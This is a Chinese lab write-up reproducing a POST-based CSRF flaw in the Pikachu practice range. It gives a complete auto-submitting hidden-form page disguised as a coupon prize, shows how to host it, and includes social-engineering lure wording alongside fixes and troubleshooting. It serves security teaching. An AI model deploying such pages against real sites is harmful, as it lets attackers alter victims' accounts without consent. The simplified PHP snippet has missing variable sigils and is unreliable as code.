# Pikachu CSRF (POST) 漏洞复现报告

## 1. 漏洞概述

| 项目 | 说明 |
| --- | --- |
| 漏洞类型 | 跨站请求伪造（CSRF）—— POST 类型 |
| 风险等级 | 中危（可导致受害者以当前身份执行非自愿操作，如修改个人信息） |
| 影响范围 | 使用 POST 请求执行敏感操作但未添加 CSRF Token 或 Referer 校验的 Web 应用 |

## 2. 环境说明

- **靶机**：Windows 10 + phpStudy（Apache 2.4 + PHP 5.2.17）
- **靶场**：Pikachu（`vul/csrf/csrfpost/csrf_post_edit.php`）
- **攻击机**：本机（浏览器 + Python HTTP 服务）
- **辅助工具**：Burp Suite（抓包分析）、浏览器开发者工具

## 3. 漏洞原理分析

`csrf_post_edit.php` 的核心逻辑如下（简化）：

```
sex =_POST['sex'];
phonenum =_POST['phonenum'];
add =_POST['add'];
email =_POST['email'];
update_sql = "UPDATE member SET sex='sex', phonenum='phonenum', address='add', email='$email' WHERE id=1";
mysqli_query(conn,update_sql);
```

- 所有修改个人信息的操作都通过 **POST 请求** 完成，参数在请求体中。
- 后端没有校验请求来源（无 Referer 检查、无 CSRF Token）。
- 虽然 POST 请求无法像 GET 那样通过 `<img>` 标签自动触发，但攻击者可以构造一个自动提交的隐藏表单页面，诱导受害者访问，从而在受害者不知情的情况下提交 POST 请求。

## 4. 复现步骤

### 4.1 登录靶场并抓取正常请求

1. 使用测试账号（如 `vince / 123456`）登录 Pikachu。
2. 进入 **CSRF → CSRF(post)** 页面。
3. 修改任意字段（如地址改为 `shanghai`），点击提交。
4. 使用 Burp Suite 或浏览器开发者工具捕获 POST 请求：

```
POST /pikachu/vul/csrf/csrfpost/csrf_post_edit.php HTTP/1.1
Host: 127.0.0.1
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=xxxxxxxxxxxx
sex=boy&phonenum=18626545453&add=shanghai&email=vince%40pikachu.com&submit=submit
```

### 4.2 构造恶意 HTML 页面（自动提交表单）

创建 `evil_csrf_post.html`，内容如下：

```
<!DOCTYPE html>
<html>
<head>
<title>恭喜获奖</title>
</head>
<body>
恭喜您获得一张优惠券！
<form id="csrf_form" action="http://127.0.0.1/pikachu/vul/csrf/csrfpost/csrf_post_edit.php" method="POST">
<input type="hidden" name="sex" value="girl">
<input type="hidden" name="phonenum" value="110">
<input type="hidden" name="add" value="hacked">
<input type="hidden" name="email" value="hacker@evil.com">
<input type="hidden" name="submit" value="submit">
</form>
<script>
window.onload = function() {
document.getElementById("csrf_form").submit();
};
</script>
</body>
</html>
```

> **注意**：`action` 地址、参数名必须与原始抓包完全一致。

### 4.3 托管恶意页面

在攻击机（本机）启动一个 HTTP 服务：

```
python -m http.server 8000
```

恶意页面地址为 `http://127.0.0.1:8000/evil_csrf_post.html`。

### 4.4 诱导受害者访问

- 将恶意页面地址发送给已登录的受害者（例如用另一个浏览器窗口模拟）。
- 或者使用社交工程话术：“点击查看您的专属优惠券”。

### 4.5 验证攻击效果

受害者打开恶意页面后，浏览器自动向 `csrf_post_edit.php` 发送 POST 请求（携带受害者的 Cookie）。刷新受害者的会员中心页面，个人信息已被篡改为攻击者设定的值。

**通关标志**：受害者信息被修改 ✅

## 5. 风险分析

- 攻击者无需窃取用户密码，只需诱导用户访问一个精心构造的页面，即可执行敏感操作。
- POST 型 CSRF 比 GET 型更难防范，因为攻击者需要构造表单页面，但一旦成功，危害与 GET 型相同。
- 如果此类漏洞出现在修改密码、转账、删除资源等高风险接口，可能导致账户被盗或财产损失。

## 6. 修复建议

- **添加 CSRF Token**：每次表单生成时附带随机 Token，提交时校验。
- **Referer / Origin 校验**：检查请求来源是否为本站点（可作为辅助手段）。
- **SameSite Cookie 属性**：将 Session Cookie 的 SameSite 属性设为 `Strict` 或 `Lax`，限制跨站携带 Cookie。
- **重要操作二次确认**：如修改密码、转账等，要求输入原密码或验证码。
- **使用自定义请求头**：如 `X-Requested-With: XMLHttpRequest`，并校验其存在性（仅限 AJAX 请求）。

## 7. 排错记录

| 现象 | 原因 | 解决方法 |
|------|------|----------|
| 打开恶意页面后跳转到登录页 | 受害者未登录或 Session 过期 | 确保受害者先登录靶场，再打开恶意页面 |
| 页面显示“信息修改成功”但数据没变 | 参数名写错（如 `phonenum` 写成 `phone`） | 对比原始抓包中的参数名，一字不差 |
| 表单提交后出现 405 Method Not Allowed | `action` 地址指向了 GET 处理的脚本 | 确认地址是 `csrf_post_edit.php`，不是 `csrf_get_edit.php` |
| 自动提交未触发 | JavaScript 被禁用或浏览器阻止 | 改用 `<form>` 的 `onsubmit` 或在页面加载后使用 `setTimeout` 延迟提交 |
| 使用 `localhost` 和 `127.0.0.1` 混合导致 Cookie 不共享 | Cookie 域名绑定问题 | 统一使用 `127.0.0.1` 或统一使用 `localhost` |
| 表单提交后页面闪了一下但无变化 | 提交后跳转了，但没有刷新受害者页面 | 手动刷新受害者页面确认数据变更 |

## 8. 参考资料

- Pikachu 源码：`vul/csrf/csrfpost/csrf_post_edit.php`
- [OWASP Cross-Site Request Forgery (CSRF)](https://owasp.org/www-community/attacks/csrf)
- [SameSite Cookie 详解](https://developer.mozilla.org/zh-CN/docs/Web/HTTP/Headers/Set-Cookie/SameSite)
- [Pikachu 靶场官方仓库](https://github.com/zhuifengshaonianhanlu/pikachu)